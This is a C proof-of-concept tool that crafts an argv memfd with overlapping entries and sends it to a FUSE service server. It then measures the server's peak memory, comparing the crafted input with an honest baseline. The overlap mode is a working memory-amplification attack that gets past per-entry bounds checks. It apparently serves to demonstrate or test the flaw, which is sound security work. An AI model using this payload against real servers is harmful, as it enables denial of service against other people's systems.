/*
 * Play a mount helper towards a fuse service server and hand it a crafted
 * argv memfd, then watch the server's peak memory.
 *
 *   opt-svcargs <socket> <mode> <file-size> <argc>
 *
 * Modes:
 *   overlap   every argv entry is {pos 0, len file-size}: each one passes the
 *             per-entry bounds check, but the server reads the whole file
 *             once per entry
 *   honest    argc short strings laid out one after another, as
 *             fuservicemount3 writes them
 *
 * Prints "svc <mode> <size> <argc> <seconds> <server VmHWM kB> <exit note>".
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <time.h>
#include <unistd.h>

#define HELLO_CMD	0x53414654
#define HELLO_REPLY	0x4c415354
#define OPEN_REPLY	0x46494c45
#define ARGS_MAGIC	0x41524753

struct hello {
	uint32_t magic;
	uint16_t min_version;
	uint16_t max_version;
	uint32_t flags;
};

static int send_file(int s, const char *path, int fd)
{
	size_t len = 8 + strlen(path) + 1;
	char *buf = calloc(1, len);
	uint32_t magic = htonl(OPEN_REPLY);
	char cbuf[CMSG_SPACE(sizeof(int))] = { 0 };
	struct iovec iov = { buf, len };
	struct msghdr msg = { .msg_iov = &iov, .msg_iovlen = 1,
			      .msg_control = cbuf,
			      .msg_controllen = sizeof(cbuf) };
	struct cmsghdr *c = CMSG_FIRSTHDR(&msg);
	ssize_t r;

	memcpy(buf, &magic, 4);
	strcpy(buf + 8, path);
	c->cmsg_level = SOL_SOCKET;
	c->cmsg_type = SCM_RIGHTS;
	c->cmsg_len = CMSG_LEN(sizeof(int));
	memcpy(CMSG_DATA(c), &fd, sizeof(int));
	r = sendmsg(s, &msg, MSG_EOR | MSG_NOSIGNAL);
	free(buf);
	return r == (ssize_t)len ? 0 : -1;
}

static long vmhwm(pid_t pid)
{
	char path[64], line[256];
	long kb = -1;
	FILE *f;

	snprintf(path, sizeof(path), "/proc/%d/status", pid);
	f = fopen(path, "r");
	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f))
		if (sscanf(line, "VmHWM: %ld", &kb) == 1)
			break;
	fclose(f);
	return kb;
}

int main(int argc, char **argv)
{
	struct sockaddr_un sun = { .sun_family = AF_UNIX };
	struct hello hello = {
		.magic = htonl(HELLO_CMD),
		.min_version = htons(1),
		.max_version = htons(1),
	};
	char reply[8];
	struct ucred cred;
	socklen_t credlen = sizeof(cred);
	const char *mode;
	long size, nargs, peak = 0, kb;
	struct timespec t0, t1;
	uint32_t *hdr;
	char *file;
	int s, mfd, devfd;
	const char *note = "server still running";

	if (argc < 5) {
		fprintf(stderr, "usage: %s socket mode size argc\n", argv[0]);
		return 2;
	}
	mode = argv[2];
	size = atol(argv[3]);
	nargs = atol(argv[4]);

	file = calloc(1, size);
	hdr = (uint32_t *)file;
	hdr[0] = htonl(ARGS_MAGIC);
	hdr[1] = htonl(nargs);
	if (!strcmp(mode, "overlap")) {
		if (8 + nargs * 8 > size) {
			fprintf(stderr, "argc does not fit\n");
			return 2;
		}
		for (long i = 0; i < nargs; i++) {
			hdr[2 + 2 * i] = htonl(0);
			hdr[3 + 2 * i] = htonl(size);
		}
	} else {
		long pos = 8 + nargs * 8;

		if (pos + nargs * 2 > size) {
			fprintf(stderr, "argc does not fit\n");
			return 2;
		}
		for (long i = 0; i < nargs; i++) {
			hdr[2 + 2 * i] = htonl(pos);
			hdr[3 + 2 * i] = htonl(2);
			file[pos] = 'a';
			pos += 2;
		}
	}
	mfd = memfd_create("argv", MFD_CLOEXEC);
	if (mfd < 0 || write(mfd, file, size) != size) {
		perror("memfd");
		return 2;
	}

	s = socket(AF_UNIX, SOCK_SEQPACKET | SOCK_CLOEXEC, 0);
	snprintf(sun.sun_path, sizeof(sun.sun_path), "%s", argv[1]);
	if (connect(s, (struct sockaddr *)&sun, sizeof(sun))) {
		perror("connect");
		return 2;
	}
	getsockopt(s, SOL_SOCKET, SO_PEERCRED, &cred, &credlen);

	clock_gettime(CLOCK_MONOTONIC, &t0);
	if (send(s, &hello, sizeof(hello), MSG_EOR) != sizeof(hello) ||
	    recv(s, reply, sizeof(reply), 0) != sizeof(reply)) {
		perror("hello");
		return 2;
	}
	devfd = open("/dev/fuse", O_RDWR | O_CLOEXEC);
	if (devfd < 0 || send_file(s, "argv", mfd) ||
	    send_file(s, "fusedev", devfd)) {
		perror("send files");
		return 2;
	}

	/* Watch until the server exits or its peak stops growing for 3 s */
	for (int still = 0; still < 30;) {
		kb = vmhwm(cred.pid);
		if (kb < 0) {
			note = "server exited";
			break;
		}
		if (kb > peak) {
			peak = kb;
			still = 0;
		} else {
			still++;
		}
		usleep(100000);
	}
	clock_gettime(CLOCK_MONOTONIC, &t1);
	printf("svc %s %ld %ld %.3f %ld %s\n", mode, size, nargs,
	       (t1.tv_sec - t0.tv_sec) + (t1.tv_nsec - t0.tv_nsec) / 1e9,
	       peak, note);
	close(s);
	return 0;
}
